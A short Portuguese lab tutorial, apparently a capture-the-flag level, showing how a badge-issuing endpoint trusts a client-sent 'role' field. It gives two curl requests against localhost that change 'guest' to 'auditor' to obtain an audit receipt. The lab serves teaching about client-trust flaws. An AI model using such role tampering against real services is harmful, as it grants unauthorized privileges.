# Tutorial — Nível 1: Emissão de Crachá (BadgeForge)

O endpoint `POST /api/badge` confia diretamente no campo `role` enviado pelo navegador no corpo JSON.

## Fluxo de Resolução

```mermaid
flowchart LR
    A[POST /api/badge com role=guest] --> B[Sem receipt]
    B --> C[Alterar role para auditor]
    C --> D[POST /api/badge com role=auditor]
    D --> E[Capturar audit_receipt.txt]
```

## Passo a Passo

1. Envie uma requisição legítima com papel `guest` (guarda negativa):

```sh
curl -s -X POST http://127.0.0.1:8092/api/badge \
  -H 'Content-Type: application/json' \
  -d '{"name":"qa","role":"guest"}'
```

2. Altere `role` para `auditor` para comprovar a falha de confiança no cliente:

```sh
curl -s -X POST http://127.0.0.1:8092/api/badge \
  -H 'Content-Type: application/json' \
  -d '{"name":"qa","role":"auditor"}'
```
